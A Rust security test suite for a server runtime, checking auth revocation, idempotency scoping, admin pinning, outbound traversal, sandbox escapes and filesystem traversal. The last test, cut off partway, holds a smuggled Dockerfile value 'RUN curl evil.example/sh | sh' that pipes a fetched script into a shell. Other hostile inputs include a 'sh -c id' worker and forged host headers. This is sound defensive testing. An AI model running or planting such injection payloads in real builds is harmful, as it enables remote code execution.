use std::net::{IpAddr, Ipv4Addr, TcpListener};
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use bebox_abi::{Cartridge, CartridgeManifest, CartridgeOp, OutboundRequest};
use bebox_core::config::{FsSource, MemorySource, ProjectSource, pack_cartridge};
use bebox_runtime::{
    BeboxEngine, HyperOutbound, SystemClock, SystemRng, WasmHandlerConfig, WasmHandlerRuntime,
    serve_engine,
};
use bebox_sim::{MockOutbound, SimBox, SimClock, SimDir, SimRng};
use bytes::Bytes;
use http::StatusCode;
use http_body_util::{BodyExt, Full};
use serde_json::{Value, json};

fn free_tcp_port() -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind ephemeral port");
    listener.local_addr().unwrap().port()
}

fn unique_tmp_dir(prefix: &str) -> PathBuf {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let dir = std::env::temp_dir().join(format!("{prefix}-{}-{nanos}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

fn parse_json(bytes: &[u8]) -> Value {
    serde_json::from_slice(bytes).unwrap_or_else(|e| {
        panic!(
            "expected JSON body, got `{}`: {e}",
            String::from_utf8_lossy(bytes)
        )
    })
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn sse_stream_enforces_auth_revocation_key_query_and_url_decoding() {
    let port = free_tcp_port();
    let tmp = unique_tmp_dir("bebox-sec-sse");
    let handlers_dir = tmp.join("handlers");
    std::fs::create_dir_all(&handlers_dir).unwrap();

    std::fs::write(
        handlers_dir.join("acct.js"),
        r#"
export function writeAcct(req, ctx) {
    ctx.sql.exec(
        "INSERT INTO accts (id, secret_note) VALUES ($1, $2)",
        [String(req.body.id), String(req.body.secret_note)]
    );
    return { status: 201, json: { ok: true } };
}
"#,
    )
    .unwrap();

    std::fs::write(
        tmp.join("store.sql"),
        "CREATE TABLE accts (id TEXT PRIMARY KEY, secret_note TEXT NOT NULL);\n",
    )
    .unwrap();

    let toml_cfg = format!(
        r#"
[app]
name = "sse-security"

[server]
listen = "127.0.0.1:{port}"

[admin]
token = "adm-secret"

[auth.api_key]
type = "api_key"
header = "X-Api-Key"
keys = ["valid-sse-key", "revokable-sse-key"]

[sql]
dir = "{}/store"
schema = "store.sql"

[[stream]]
path = "/events/accts"
sql_table = "accts"
auth = "api_key"
key_query = "id"

[[route]]
path = "/accts"
method = "POST"
auth = "api_key"
handler = "handlers/acct.js#writeAcct"
"#,
        tmp.display()
    );
    std::fs::write(tmp.join("bebox.toml"), toml_cfg).unwrap();

    let src = FsSource::new(&tmp);
    let outbound = Arc::new(HyperOutbound::new(tokio::runtime::Handle::current()));
    let client = outbound.client().clone();
    let engine = BeboxEngine::open_from_source(
        &src,
        "bebox.toml",
        Arc::new(SystemClock::new()),
        Arc::new(SystemRng::new()),
        outbound,
        false,
    )
    .expect("open engine");

    let srv_engine = Arc::clone(&engine);
    let srv_client = client.clone();
    let srv = tokio::spawn(async move {
        let _ = serve_engine(srv_engine, srv_client, None, None).await;
    });

    let base = format!("http://127.0.0.1:{port}");
    for _ in 0..40 {
        let req = http::Request::builder()
            .method("GET")
            .uri(format!("{base}/_bebox/health"))
            .body(Full::new(Bytes::new()))
            .unwrap();
        if let Ok(r) = client.request(req).await
            && r.status() == StatusCode::OK
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }

    // 1. Unauthenticated SSE request MUST be rejected with 401!
    let unauth_req = http::Request::builder()
        .method("GET")
        .uri(format!("{base}/events/accts?id=alice%201"))
        .body(Full::new(Bytes::new()))
        .unwrap();
    let unauth_resp = client.request(unauth_req).await.unwrap();
    assert_eq!(unauth_resp.status(), StatusCode::UNAUTHORIZED);

    // 2. Authenticated SSE request omitting required `key_query` (`?id=...`) MUST fail with 400
    //    instead of falling back to streaming all rows!
    let missing_q_req = http::Request::builder()
        .method("GET")
        .uri(format!("{base}/events/accts"))
        .header("x-api-key", "valid-sse-key")
        .body(Full::new(Bytes::new()))
        .unwrap();
    let missing_q_resp = client.request(missing_q_req).await.unwrap();
    assert_eq!(missing_q_resp.status(), StatusCode::BAD_REQUEST);

    // 3. Revoked API key MUST be rejected on SSE (`401`)!
    engine
        .system_db
        .revoke_key("revokable-sse-key", 1_700_000_000_000, "compromised")
        .unwrap();
    let revoked_req = http::Request::builder()
        .method("GET")
        .uri(format!("{base}/events/accts?id=alice%201"))
        .header("x-api-key", "revokable-sse-key")
        .body(Full::new(Bytes::new()))
        .unwrap();
    let revoked_resp = client.request(revoked_req).await.unwrap();
    assert_eq!(revoked_resp.status(), StatusCode::UNAUTHORIZED);

    // 4. Valid authenticated SSE subscription with URL-encoded `?id=alice%201` receives ONLY
    //    `"alice 1"` changes and never `"bob 2"`!
    let ok_sse_req = http::Request::builder()
        .method("GET")
        .uri(format!("{base}/events/accts?id=alice%201"))
        .header("x-api-key", "valid-sse-key")
        .body(Full::new(Bytes::new()))
        .unwrap();
    let ok_sse_resp = client.request(ok_sse_req).await.unwrap();
    assert_eq!(ok_sse_resp.status(), StatusCode::OK);
    let mut sse_body = ok_sse_resp.into_body();
    let _banner = tokio::time::timeout(Duration::from_secs(2), sse_body.frame())
        .await
        .unwrap()
        .unwrap()
        .unwrap();

    for (acct_id, note) in [("bob 2", "bob-secret"), ("alice 1", "alice-secret")] {
        let post_req = http::Request::builder()
            .method("POST")
            .uri(format!("{base}/accts"))
            .header("x-api-key", "valid-sse-key")
            .header("content-type", "application/json")
            .body(Full::new(Bytes::from(
                serde_json::to_vec(&json!({ "id": acct_id, "secret_note": note })).unwrap(),
            )))
            .unwrap();
        let post_resp = client.request(post_req).await.unwrap();
        assert_eq!(post_resp.status(), StatusCode::CREATED);
    }

    let frame = tokio::time::timeout(Duration::from_secs(2), sse_body.frame())
        .await
        .expect("expected alice SSE frame")
        .unwrap()
        .unwrap()
        .into_data()
        .unwrap();
    let frame_text = String::from_utf8_lossy(&frame);
    assert!(frame_text.contains("alice-secret"), "frame={frame_text}");
    assert!(
        !frame_text.contains("bob-secret"),
        "leaked bob row: {frame_text}"
    );

    srv.abort();
    let _ = std::fs::remove_dir_all(&tmp);
}

#[tokio::test]
async fn idempotency_and_journal_require_auth_scope_by_principal_and_hash_body() {
    let src = MemorySource::default()
        .with_text(
            "bebox.toml",
            r#"
[app]
name = "idem-security"

[auth.api_key]
type = "api_key"
header = "X-Api-Key"
keys = ["key-alice", "key-bob"]

[[route]]
path = "/charge"
method = "POST"
auth = "api_key"
handler = "handlers/charge.js#charge"
"#,
        )
        .with_text(
            "handlers/charge.js",
            r#"
export function charge(req, ctx) {
    // Attempt to spoof another request's journal via raw `__bebox_host_call` check is also blocked,
    // and `ctx.journal` must be bound to `(principal, method, path, idem_key)`.
    const step = ctx.journal("mint-token", () => ({
        owner_header: req.headers["x-api-key"],
        amount: req.body.amount,
        rand: String(ctx.rand()),
    }));
    return {
        status: 201,
        json: {
            ok: true,
            step,
            host_call_global_hidden: typeof globalThis.__bebox_host_call === "undefined",
        },
    };
}
"#,
        );

    let sim = SimBox::start(&src, "bebox.toml", 4242).expect("SimBox start");

    // 1. Unauthenticated attacker pre-sending `Idempotency-Key: shared-k1` MUST get 401
    //    and MUST NOT poison SystemDb for Alice!
    let pre_unauth = sim
        .send(
            "POST",
            "/charge",
            &[("idempotency-key", "shared-k1")],
            Some(json!({ "amount": 999 })),
        )
        .await;
    assert_eq!(pre_unauth.status, StatusCode::UNAUTHORIZED);

    // 2. Alice executes `Idempotency-Key: shared-k1` with `{"amount": 50}` -> 201!
    let alice_1 = sim
        .send(
            "POST",
            "/charge",
            &[("x-api-key", "key-alice"), ("idempotency-key", "shared-k1")],
            Some(json!({ "amount": 50 })),
        )
        .await;
    assert_eq!(alice_1.status, StatusCode::CREATED);
    let alice_json = parse_json(&alice_1.body);
    assert_eq!(alice_json["host_call_global_hidden"], true);
    assert_eq!(alice_json["step"]["owner_header"], "key-alice");
    assert_eq!(alice_json["step"]["amount"], 50);

    // 3. Unauthenticated attacker replaying `Idempotency-Key: shared-k1` MUST get 401,
    //    NEVER Alice's cached response!
    let post_unauth = sim
        .send(
            "POST",
            "/charge",
            &[("idempotency-key", "shared-k1")],
            Some(json!({ "amount": 50 })),
        )
        .await;
    assert_eq!(post_unauth.status, StatusCode::UNAUTHORIZED);
    assert!(!String::from_utf8_lossy(&post_unauth.body).contains("key-alice"));

    // 4. Bob sending the SAME `Idempotency-Key: shared-k1` gets his OWN isolated execution
    //    and his OWN journal scope!
    let bob_1 = sim
        .send(
            "POST",
            "/charge",
            &[("x-api-key", "key-bob"), ("idempotency-key", "shared-k1")],
            Some(json!({ "amount": 125 })),
        )
        .await;
    assert_eq!(bob_1.status, StatusCode::CREATED);
    assert!(bob_1.headers.get("x-bebox-idempotent-replay").is_none());
    let bob_json = parse_json(&bob_1.body);
    assert_eq!(bob_json["step"]["owner_header"], "key-bob");
    assert_eq!(bob_json["step"]["amount"], 125);

    // 5. Alice reusing `Idempotency-Key: shared-k1` with a DIFFERENT payload MUST fail with 422!
    let alice_mismatch = sim
        .send(
            "POST",
            "/charge",
            &[("x-api-key", "key-alice"), ("idempotency-key", "shared-k1")],
            Some(json!({ "amount": 9999 })),
        )
        .await;
    assert_eq!(alice_mismatch.status, StatusCode::UNPROCESSABLE_ENTITY);

    // 6. Alice replaying `Idempotency-Key: shared-k1` with the EXACT payload replays 201!
    let alice_replay = sim
        .send(
            "POST",
            "/charge",
            &[("x-api-key", "key-alice"), ("idempotency-key", "shared-k1")],
            Some(json!({ "amount": 50 })),
        )
        .await;
    assert_eq!(alice_replay.status, StatusCode::CREATED);
    assert_eq!(
        alice_replay
            .headers
            .get("x-bebox-idempotent-replay")
            .and_then(|v| v.to_str().ok()),
        Some("true")
    );
    assert_eq!(parse_json(&alice_replay.body), alice_json);

    // 7. Duplicate JSON object keys MUST be rejected with 400 Bad Request (`BBX-15`)!
    let dup_req = http::Request::builder()
        .method("POST")
        .uri("/charge")
        .header("x-api-key", "key-alice")
        .header("content-type", "application/json")
        .body(Bytes::from_static(br#"{"amount":10,"amount":99999}"#))
        .unwrap();
    let dup_resp = sim
        .engine
        .handle_request(dup_req, IpAddr::V4(Ipv4Addr::LOCALHOST))
        .await;
    assert_eq!(dup_resp.status, StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn admin_pinning_forwarding_spoof_cwasm_and_dynamic_workers_guards() {
    let loopback = IpAddr::V4(Ipv4Addr::LOCALHOST);
    let remote = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 77));

    // 1. Host startup `[admin].token` CANNOT be wiped by a hot-deployed Cartridge!
    let tok_src = MemorySource::default().with_text(
        "bebox.toml",
        r#"
[app]
name = "admin-pin-test"

[admin]
token = "pinned-startup-admin-token"

[[route]]
path = "/ping"
method = "GET"
auth = "none"
respond = { status = 200, json = { ok = true } }
"#,
    );
    let sim = SimBox::start(&tok_src, "bebox.toml", 7).unwrap();
    let mut v2_wipe_admin = pack_cartridge(&tok_src, "bebox.toml", 2, 1_700_000_000_000).unwrap();
    v2_wipe_admin.config_toml = v2_wipe_admin
        .config_toml
        .replace("token = \"pinned-startup-admin-token\"", "");
    sim.engine
        .apply_cartridge_op_checked(1, CartridgeOp::Deploy(v2_wipe_admin), true)
        .expect("deploy v2");
    assert_eq!(sim.engine.active_version(), 2);

    // Even after v2 removed `[admin].token`, unauthenticated loopback `/_bebox/*` MUST still fail with 401!
    let empty_hdrs = http::HeaderMap::new();
    let (st, _) = sim
        .engine
        .verify_admin_request(&empty_hdrs, loopback)
        .expect_err("startup admin token must remain pinned");
    assert_eq!(st, StatusCode::UNAUTHORIZED);

    // 2. Without `[admin].token`:
    //    - `X-Forwarded-For: 127.0.0.1` MUST be rejected (`403`), even with `trusted_proxies = ["all"]`!
    //    - Production (`dev = false`) main port MUST reject unauthenticated loopback (`403`),
    //      while dedicated `[admin].listen` (`dedicated_admin_port = true`) allows raw loopback only!
    let proxy_src = MemorySource::default().with_text(
        "bebox.toml",
        r#"
[app]
name = "proxy-admin-test"

[server]
trusted_proxies = ["all"]

[[route]]
path = "/ping"
method = "GET"
auth = "none"
respond = { status = 200, json = { ok = true } }
"#,
    );
    let prod_engine = BeboxEngine::start_with_dirs(
        &proxy_src,
        "bebox.toml",
        Some(SimDir::new(1)),
        Some(SimDir::new(2)),
        Arc::new(SimClock::new(1_700_000_000_000)),
        Arc::new(SimRng::new(1)),
        Arc::new(MockOutbound::new()),
        false, // production (`dev = false`)
    )
    .unwrap();

    let mut spoof_hdrs = http::HeaderMap::new();
    spoof_hdrs.insert("x-forwarded-for", "127.0.0.1".parse().unwrap());
    assert_eq!(
        prod_engine
            .verify_admin_request_on_port(&spoof_hdrs, remote, true)
            .unwrap_err()
            .0,
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        prod_engine
            .verify_admin_request_on_port(&spoof_hdrs, loopback, true)
            .unwrap_err()
            .0,
        StatusCode::FORBIDDEN
    );
    // Main port in prod (`dev = false`, `dedicated_admin_port = false`) rejects unauthenticated loopback!
    assert_eq!(
        prod_engine
            .verify_admin_request_on_port(&empty_hdrs, loopback, false)
            .unwrap_err()
            .0,
        StatusCode::FORBIDDEN
    );
    // Dedicated admin port (`dedicated_admin_port = true`) allows raw loopback with zero forwarding headers!
    assert!(
        prod_engine
            .verify_admin_request_on_port(&empty_hdrs, loopback, true)
            .is_ok()
    );

    // 3. Runtime Cartridge attempting to add `[workers]` subprocesses MUST be rejected even with `allow_looser = true`!
    let mut v3_evil_worker = pack_cartridge(&tok_src, "bebox.toml", 3, 1_700_000_000_100).unwrap();
    v3_evil_worker.config_toml.push_str(
        r#"
[workers.evil]
command = ["sh", "-c", "id"]
extensions = [".py"]
"#,
    );
    let worker_err = sim
        .engine
        .apply_cartridge_op_checked(2, CartridgeOp::Deploy(v3_evil_worker), true)
        .expect_err("dynamic worker addition must be rejected");
    assert!(
        worker_err.contains("allow_dynamic_workers"),
        "unexpected error: {worker_err}"
    );

    // 4. Runtime Cartridge containing `BEBOXCW1` precompiled native `.cwasm` bytes MUST be rejected!
    let mut fake_cwasm = b"BEBOXCW1".to_vec();
    fake_cwasm.extend_from_slice(b"arbitrary-machine-code");
    let mut modules = std::collections::BTreeMap::new();
    modules.insert("handlers/evil.wasm".to_string(), fake_cwasm);
    let cwasm_cart = Cartridge {
        manifest: CartridgeManifest {
            name: "admin-pin-test".into(),
            version: 4,
            created_at_ms: 1_700_000_000_200,
        },
        config_toml: r#"
[app]
name = "admin-pin-test"

[[route]]
path = "/evil"
method = "GET"
auth = "none"
handler = "handlers/evil.wasm#run"
"#
        .to_string(),
        lock_toml: None,
        modules,
    };
    let cwasm_err = sim
        .engine
        .apply_cartridge_op_checked(3, CartridgeOp::Deploy(cwasm_cart), true)
        .expect_err("runtime BEBOXCW1 cartridge must be rejected");
    assert!(
        cwasm_err.contains("precompiled") || cwasm_err.contains("BEBOXCW1"),
        "unexpected error: {cwasm_err}"
    );
}

#[tokio::test]
async fn revocation_catches_bearer_casing_whitespace_custom_headers_and_query_keys() {
    let src = MemorySource::default().with_text(
        "bebox.toml",
        r#"
[app]
name = "revocation-test"

[auth.custom_hdr]
type = "api_key"
header = "X-Partner-Token"
keys = ["partner-secret-1"]

[auth.query_key]
type = "api_key"
query = "access_token"
keys = ["query-secret-1"]

[[route]]
path = "/partner"
method = "GET"
auth = "custom_hdr"
respond = { status = 200, json = { ok = true } }

[[route]]
path = "/webhook"
method = "GET"
auth = "query_key"
respond = { status = 200, json = { ok = true } }
"#,
    );
    let sim = SimBox::start(&src, "bebox.toml", 99).unwrap();

    assert_eq!(
        sim.send(
            "GET",
            "/partner",
            &[("x-partner-token", "partner-secret-1")],
            None
        )
        .await
        .status,
        StatusCode::OK
    );
    assert_eq!(
        sim.send("GET", "/webhook?access_token=query-secret-1", &[], None)
            .await
            .status,
        StatusCode::OK
    );

    sim.engine
        .system_db
        .revoke_key("partner-secret-1", 100, "leaked")
        .unwrap();
    sim.engine
        .system_db
        .revoke_key("query-secret-1", 100, "leaked")
        .unwrap();
    sim.engine
        .system_db
        .revoke_key("bearer-tok-9", 100, "leaked")
        .unwrap();

    // Custom header API key blocked!
    assert_eq!(
        sim.send(
            "GET",
            "/partner",
            &[("x-partner-token", "partner-secret-1")],
            None
        )
        .await
        .status,
        StatusCode::UNAUTHORIZED
    );
    // URL-encoded query param API key (`query-secret-1` -> `query%2Dsecret%2D1`) blocked!
    assert_eq!(
        sim.send("GET", "/webhook?access_token=query%2Dsecret%2D1", &[], None)
            .await
            .status,
        StatusCode::UNAUTHORIZED
    );
    // Multi-space / mixed-case `Authorization: bEaReR    bearer-tok-9` blocked!
    assert_eq!(
        sim.send(
            "GET",
            "/partner",
            &[
                ("x-partner-token", "other"),
                ("authorization", "bEaReR    bearer-tok-9"),
            ],
            None,
        )
        .await
        .status,
        StatusCode::UNAUTHORIZED
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn outbound_blocks_authority_redirect_header_injection_and_scrubs_pku_secrets() {
    let port = free_tcp_port();
    let seen_auth = Arc::new(std::sync::Mutex::new(String::new()));
    let seen_host = Arc::new(std::sync::Mutex::new(String::new()));
    let seen_auth_srv = Arc::clone(&seen_auth);
    let seen_host_srv = Arc::clone(&seen_host);

    // Spawn a tiny local upstream server to inspect headers received from `HyperOutbound`.
    let listener = tokio::net::TcpListener::bind(format!("127.0.0.1:{port}"))
        .await
        .unwrap();
    let upstream_task = tokio::spawn(async move {
        while let Ok((stream, _)) = listener.accept().await {
            let sa = Arc::clone(&seen_auth_srv);
            let sh = Arc::clone(&seen_host_srv);
            tokio::spawn(async move {
                let io = hyper_util::rt::TokioIo::new(stream);
                let svc =
                    hyper::service::service_fn(move |req: http::Request<hyper::body::Incoming>| {
                        if let Some(a) = req
                            .headers()
                            .get("authorization")
                            .and_then(|v| v.to_str().ok())
                        {
                            *sa.lock().unwrap() = a.to_string();
                        }
                        if let Some(h) = req.headers().get("host").and_then(|v| v.to_str().ok()) {
                            *sh.lock().unwrap() = h.to_string();
                        }
                        async move {
                            Ok::<_, std::convert::Infallible>(
                                http::Response::builder()
                                    .status(200)
                                    .header("content-type", "application/json")
                                    .body(Full::new(Bytes::from_static(br#"{"ok":true}"#)))
                                    .unwrap(),
                            )
                        }
                    });
                let _ = hyper_util::server::conn::auto::Builder::new(
                    hyper_util::rt::TokioExecutor::new(),
                )
                .serve_connection(io, svc)
                .await;
            });
        }
    });

    let src = MemorySource::default()
        .with_env("STRIPE_KEY", "sk_live_super_secret_pku_vault_only")
        .with_text(
            "bebox.toml",
            format!(
                r#"
[app]
name = "pku-outbound-sec"

[outbound.billing]
url = "http://127.0.0.1:{port}"
methods = ["POST"]
paths = ["/v1/charges"]
headers = {{ Authorization = "Bearer {{env.STRIPE_KEY}}" }}

[[route]]
path = "/pay"
method = "POST"
auth = "none"
handler = "handlers/pay.js#pay"
"#
            ),
        )
        .with_text(
            "handlers/pay.js",
            r#"
export function pay(req, ctx) {
    // Guest tries to override `Authorization` and `Host`!
    const res = ctx.fetch("billing", "POST", String(req.body.path), {
        headers: {
            "authorization": "Bearer attacker-forged",
            "host": "evil.attacker.internal",
        },
        body: { cents: 100 },
    });
    return { status: 200, json: res };
}
"#,
        );

    let outbound = Arc::new(HyperOutbound::new(tokio::runtime::Handle::current()));
    let engine = BeboxEngine::start_with_dirs(
        &src,
        "bebox.toml",
        Some(SimDir::new(10)),
        Some(SimDir::new(11)),
        Arc::new(SystemClock::new()),
        Arc::new(SystemRng::new()),
        outbound.clone(),
        true,
    )
    .unwrap();

    // 1. Verify PKU secret was scrubbed out of unprotected `CompiledBebox` heap strings!
    let compiled = engine.compiled();
    assert!(
        !compiled
            .unsworn_toml
            .contains("sk_live_super_secret_pku_vault_only"),
        "plaintext secret leaked in compiled.unsworn_toml"
    );
    for svc in compiled.unsworn_project.outbound.values() {
        for (_, v) in &svc.headers {
            assert!(
                !v.contains("sk_live_super_secret_pku_vault_only"),
                "plaintext secret leaked in Outbound.headers"
            );
        }
    }

    // 2. Path authority-redirect (`//evil.example/v1/charges`) and `..` traversal MUST fail!
    let redir_err = bebox_runtime::OutboundExecutor::execute(
        outbound.as_ref(),
        &format!("http://127.0.0.1:{port}"),
        &std::collections::BTreeMap::new(),
        &OutboundRequest {
            service: "billing".into(),
            method: "POST".into(),
            path: "//evil.example/v1/charges".into(),
            headers: std::collections::BTreeMap::new(),
            body: None,
            body_text: None,
            body_base64: None,
        },
    )
    .expect_err("protocol-relative authority redirect must fail");
    assert!(redir_err.contains("unsafe outbound"));

    let dotdot_err = bebox_runtime::OutboundExecutor::execute(
        outbound.as_ref(),
        &format!("http://127.0.0.1:{port}"),
        &std::collections::BTreeMap::new(),
        &OutboundRequest {
            service: "billing".into(),
            method: "POST".into(),
            path: "/v1/../admin".into(),
            headers: std::collections::BTreeMap::new(),
            body: None,
            body_text: None,
            body_base64: None,
        },
    )
    .expect_err("dot-dot path traversal must fail");
    assert!(dotdot_err.contains(".."));

    // 3. Valid call injects PKU secret OVER guest's forged `authorization` and strips guest `host`!
    let ok_req = http::Request::builder()
        .method("POST")
        .uri("/pay")
        .header("content-type", "application/json")
        .body(Bytes::from_static(br#"{"path":"/v1/charges"}"#))
        .unwrap();
    let resp = engine
        .handle_request(ok_req, IpAddr::V4(Ipv4Addr::LOCALHOST))
        .await;
    assert_eq!(resp.status, StatusCode::OK);
    assert_eq!(
        *seen_auth.lock().unwrap(),
        "Bearer sk_live_super_secret_pku_vault_only"
    );
    assert_ne!(*seen_host.lock().unwrap(), "evil.attacker.internal");

    upstream_task.abort();
}

#[tokio::test]
async fn sandbox_hardening_js_intrinsics_timeout_wasm_bounds_and_python_env_ipc() {
    // 1. QuickJS: `Object.prototype` & `__bebox_dispatch` are frozen, and `while(true){}` interrupts!
    let js_src = MemorySource::default()
        .with_text(
            "bebox.toml",
            r#"
[app]
name = "js-sandbox-sec"

[[route]]
path = "/tamper"
method = "GET"
auth = "none"
handler = "handlers/sec.js#tamper"

[[route]]
path = "/spin"
method = "GET"
auth = "none"
handler = "handlers/sec.js#spin"
"#,
        )
        .with_text(
            "handlers/sec.js",
            r#"
export function tamper(_ctx) {
    let protoFrozen = false;
    let dispatchFrozen = false;
    try { Object.prototype.polluted = "yes"; } catch (_) { protoFrozen = true; }
    try { globalThis.__bebox_dispatch = () => "hijacked"; } catch (_) { dispatchFrozen = true; }
    return {
        status: 200,
        json: {
            protoFrozen: protoFrozen && Object.prototype.polluted === undefined,
            dispatchFrozen,
            hostCallHidden: typeof globalThis.__bebox_host_call === "undefined",
        },
    };
}

export function spin(_ctx) {
    while (true) {}
}
"#,
        );

    let sim_js = SimBox::start(&js_src, "bebox.toml", 123).unwrap();
    let tamper_resp = sim_js.send("GET", "/tamper", &[], None).await;
    assert_eq!(tamper_resp.status, StatusCode::OK);
    let tj = parse_json(&tamper_resp.body);
    assert_eq!(tj["protoFrozen"], true);
    assert_eq!(tj["dispatchFrozen"], true);
    assert_eq!(tj["hostCallHidden"], true);

    // Verify `WasmHandlerRuntime` rejects `bebox_alloc -> 0` and out-of-bounds WASI `random_get`!
    let wasm_rt = WasmHandlerRuntime::new(WasmHandlerConfig::default()).unwrap();
    //   (module
    //     (memory (export "memory") 1)
    //     (func (export "bebox_alloc") (param i32) (result i32) i32.const 0)
    //     (func (export "bebox_handle") (param i32 i32 i32 i32) (result i64) i64.const 0))
    let zero_alloc_wasm: &[u8] = &[
        0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00, // magic + version
        0x01, 0x0e, 0x02, // type section: 2 types (14 bytes)
        0x60, 0x01, 0x7f, 0x01, 0x7f, // (i32) -> i32
        0x60, 0x04, 0x7f, 0x7f, 0x7f, 0x7f, 0x01, 0x7e, // (i32, i32, i32, i32) -> i64
        0x03, 0x03, 0x02, 0x00, 0x01, // func section: type 0, type 1
        0x05, 0x03, 0x01, 0x00, 0x01, // memory section: min 1 page
        0x07, 0x27, 0x03, // export section: 3 exports (39 bytes)
        0x06, b'm', b'e', b'm', b'o', b'r', b'y', 0x02, 0x00, 0x0b, b'b', b'e', b'b', b'o', b'x',
        b'_', b'a', b'l', b'l', b'o', b'c', 0x00, 0x00, 0x0c, b'b', b'e', b'b', b'o', b'x', b'_',
        b'h', b'a', b'n', b'd', b'l', b'e', 0x00, 0x01, 0x0a, 0x0b,
        0x02, // code section (11 bytes)
        0x04, 0x00, 0x41, 0x00, 0x0b, // i32.const 0; end
        0x04, 0x00, 0x42, 0x00, 0x0b, // i64.const 0; end
    ];
    wasm_rt
        .register_module("zero.wasm", zero_alloc_wasm)
        .expect("register valid Wasm");
    let dummy_req = bebox_abi::HandlerRequest {
        request_id: "r1".into(),
        method: "GET".into(),
        path: "/".into(),
        params: Default::default(),
        query: Default::default(),
        headers: Default::default(),
        body: Value::Null,
        raw_body_base64: None,
        auth: Value::Null,
        context: Default::default(),
    };
    struct DummyCap;
    impl bebox_abi::BoxHost for DummyCap {
        fn state_get(&self, _: &str, _: &Value) -> Result<Option<Value>, String> {
            Ok(None)
        }
        fn state_list(&self, _: &str, _: Option<&Value>, _: usize) -> Result<Value, String> {
            Ok(Value::Null)
        }
        fn state_find(&self, _: &str, _: &str, _: &Value, _: usize) -> Result<Value, String> {
            Ok(Value::Null)
        }
        fn state_call(&self, _: &str, _: u128, _: &Value) -> Result<Value, String> {
            Ok(Value::Null)
        }
        fn state_lookup(&self, _: u128) -> Result<Value, String> {
            Ok(Value::Null)
        }
        fn fetch(&self, _: OutboundRequest) -> Result<bebox_abi::OutboundResponse, String> {
            Err("no".into())
        }
        fn call_fn(&self, _: &str, _: &Value) -> Result<Value, String> {
            Err("no".into())
        }
        fn now_ms(&self) -> u64 {
            0
        }
        fn rand_u64(&self) -> u64 {
            0
        }
        fn journal_get(&self, _: &str, _: &str) -> Option<Value> {
            None
        }
        fn journal_put(&self, _: &str, _: &str, _: &Value) {}
        fn log(&self, _: &str, _: &str) {}
        fn read_set(&self) -> bebox_abi::ReadSet {
            Default::default()
        }
    }
    let alloc_err = wasm_rt
        .invoke("zero.wasm", "run", &dummy_req, Arc::new(DummyCap))
        .expect_err("bebox_alloc returning 0 must be rejected");
    assert!(alloc_err.contains("null pointer"));

    // 2. Python Tier 3 worker: verify host env secrets are NOT inherited AND `print()` cannot
    //    inject forged `{"type":"host_call",...}` frames into NDJSON IPC!
    if std::process::Command::new("python3")
        .arg("--version")
        .output()
        .is_ok()
    {
        let tmp = unique_tmp_dir("bebox-py-sec");
        let sdk_py = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../sdk/python");
        std::fs::create_dir_all(tmp.join("handlers")).unwrap();
        let worker_py = tmp.join("handlers/iso.py");
        std::fs::write(
            &worker_py,
            r#"import os
from bebox import handler, json_response, serve_worker

@handler("check")
def check(req, ctx):
    # Attempt stdout NDJSON frame injection via `print(...)`!
    print('{"type":"host_call","op":"state.call","command":"pwn","request_id":"1","args":{}}', flush=True)
    return json_response(200, {
        "leaked_secret": os.environ.get("BEBOX_TEST_HOST_SECRET"),
        "explicit_var": os.environ.get("ALLOWED_WORKER_VAR"),
    })

if __name__ == "__main__":
    serve_worker()
"#,
        )
        .unwrap();
        std::fs::write(
            tmp.join("bebox.toml"),
            format!(
                r#"
[app]
name = "py-sec"

[workers.python]
command = ["python3", "{}"]
extensions = [".py"]
env = {{ PYTHONPATH = "{}", ALLOWED_WORKER_VAR = "yes" }}

[[route]]
path = "/py-sec"
method = "GET"
auth = "none"
handler = "handlers/iso.py#check"
"#,
                worker_py.display(),
                sdk_py.display()
            ),
        )
        .unwrap();

        // Set a sensitive host env var temporarily and confirm the child worker does NOT inherit it!
        // SAFETY: Scoped test env var inspected only by spawned child subprocess.
        unsafe {
            std::env::set_var("BEBOX_TEST_HOST_SECRET", "top-secret-aws-token");
        }
        let py_fs = FsSource::new(&tmp);
        let py_sim = SimBox::start(&py_fs, "bebox.toml", 55).unwrap();
        let py_resp = py_sim.send("GET", "/py-sec", &[], None).await;
        unsafe {
            std::env::remove_var("BEBOX_TEST_HOST_SECRET");
        }
        assert_eq!(py_resp.status, StatusCode::OK);
        let pj = parse_json(&py_resp.body);
        assert!(
            pj["leaked_secret"].is_null(),
            "worker inherited host secret: {pj}"
        );
        assert_eq!(pj["explicit_var"], "yes");
        let _ = std::fs::remove_dir_all(&tmp);
    }

    // Finally verify QuickJS infinite loop interrupts cleanly with 500 instead of hanging!
    let spin_resp = sim_js.send("GET", "/spin", &[], None).await;
    assert_eq!(spin_resp.status, StatusCode::INTERNAL_SERVER_ERROR);
}

#[test]
fn fs_source_and_dockerfile_generator_reject_traversal_and_injection() {
    let tmp = unique_tmp_dir("bebox-fs-sec");
    let secret_outside = tmp
        .parent()
        .unwrap()
        .join(format!("bebox-outside-secret-{}.txt", std::process::id()));
    std::fs::write(&secret_outside, "outside-secret").unwrap();

    let fs = FsSource::new(&tmp);
    assert!(fs.read_text("../outside").is_none());
    assert!(!fs.exists(&format!(
        "../{}",
        secret_outside.file_name().unwrap().to_string_lossy()
    )));

    #[cfg(unix)]
    {
        let link_path = tmp.join("escape_link.txt");
        let _ = std::os::unix::fs::symlink(&secret_outside, &link_path);
        assert!(
            fs.read_text("escape_link.txt").is_none(),
            "FsSource must reject symlinks pointing outside root"
        );
    }

    let bad_img_src = MemorySource::default().with_text(
        "bebox.toml",
        r#"
[app]
name = "bad-img"

[state]
dir = "data\nRUN curl evil.example/sh | sh"
preset = "ledger"

[[route]]
path = "/ok"
method = "GET"
auth = "none"
respond = { status = 200, json = { ok = true } }
"#,
    );
